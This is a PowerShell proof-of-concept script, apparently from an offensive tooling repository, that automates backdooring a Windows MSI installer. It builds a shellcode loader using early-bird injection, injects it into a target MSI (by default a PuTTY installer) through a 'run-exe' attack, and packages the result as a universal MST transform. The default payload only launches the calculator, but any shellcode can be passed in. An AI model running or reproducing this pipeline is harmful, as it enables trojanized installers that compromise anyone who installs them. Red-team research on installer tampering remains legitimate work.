param(
    [string]$Shellcode,
    [string]$TargetMsi,
    [ValidateSet("auto","x64","x86")]
    [string]$Arch = "auto"
)

$ErrorActionPreference = "Stop"

# Auto-detect arch from shellcode filename
if ($Arch -eq "auto") {
    if ($Shellcode -and (Split-Path $Shellcode -Leaf) -match '86') { $Arch = "x86" }
    else { $Arch = "x64" }
}
$baseDir = Split-Path -Parent (Split-Path -Parent (Split-Path -Parent $PSScriptRoot))
$pocDir = $PSScriptRoot
$buildDir = Join-Path $pocDir "build"

if (-not (Test-Path $buildDir)) { New-Item -ItemType Directory -Path $buildDir | Out-Null }

if (-not $Shellcode) {
    if ($Arch -eq "x64") { $Shellcode = Join-Path $baseDir "shellcode\calc64.bin" }
    else { $Shellcode = Join-Path $baseDir "shellcode\calc86.bin" }
}

if (-not [System.IO.Path]::IsPathRooted($Shellcode)) {
    $candidates = @((Join-Path $baseDir $Shellcode), (Join-Path $pocDir $Shellcode))
    $resolved = $candidates | Where-Object { Test-Path $_ } | Select-Object -First 1
    if ($resolved) { $Shellcode = $resolved }
}

if (-not (Test-Path $Shellcode)) {
    Write-Error "Shellcode file not found: $Shellcode"
    exit 1
}

if (-not $TargetMsi) {
    $TargetMsi = Join-Path $baseDir "target\putty-0.67-installer.msi"
}

if (-not (Test-Path $TargetMsi)) {
    Write-Error "Target MSI not found: $TargetMsi - Run install.ps1 or target\download.ps1 first to download target MSI installers."
    exit 1
}

$loader    = Join-Path $baseDir "loader\generateLoader.py"
$snatcher  = Join-Path $baseDir "tools\MSISnatcher\msisnatcher.py"
$torch     = Join-Path $baseDir "tools\wix\torch.exe"
$universal = Join-Path $baseDir "tools\universal-mst\makeItUniversal.py"
$python    = "uv"

$loaderExe     = Join-Path $buildDir "loader.exe"
$originalMsi   = Join-Path $buildDir "original.msi"
$backdooredMsi = Join-Path $buildDir "backdoored.msi"
$mstOut        = Join-Path $buildDir "transform.mst"

Write-Host "`n[+] Shellcode  : $Shellcode" -ForegroundColor Cyan
Write-Host "[+] Target MSI : $TargetMsi" -ForegroundColor Cyan

# Step 1: Build shellcode loader EXE
Write-Host "`n[+] Step 1: Building shellcode loader EXE..." -ForegroundColor Green
& $python run --project (Split-Path $loader) $loader $Shellcode -o $loaderExe -c $Arch -t earlybird

# Step 2: Copy target MSI
Write-Host "`n[+] Step 2: Copying target MSI..." -ForegroundColor Green
Copy-Item $TargetMsi $originalMsi -Force

# Step 3: Backdoor with msisnatcher run-exe mode
Write-Host "`n[+] Step 3: Backdooring MSI with 'run-exe' attack..." -ForegroundColor Green
& $python run --project (Split-Path $snatcher) $snatcher -i $originalMsi run-exe -1 $loaderExe $backdooredMsi
if (-not (Test-Path $backdooredMsi)) {
    Write-Error "msisnatcher failed - no backdoored MSI produced."
    exit 1
}

# Step 4: Generate MST
Write-Host "`n[+] Step 4: Generating MST transform..." -ForegroundColor Green
& $torch $originalMsi $backdooredMsi -out $mstOut
if (-not (Test-Path $mstOut)) {
    Write-Error "torch.exe failed - no MST produced."
    exit 1
}

Remove-Item $backdooredMsi -Force -ErrorAction SilentlyContinue

# Step 5: Make MST universal
Write-Host "`n[+] Step 5: Patching MST to be universal..." -ForegroundColor Green
& $python run --project (Split-Path $universal) $universal $mstOut $mstOut

Write-Host "`n[+] Done!" -ForegroundColor Green
Write-Host "    Original MSI : $originalMsi" -ForegroundColor Yellow
Write-Host "    Transform    : $mstOut" -ForegroundColor Yellow
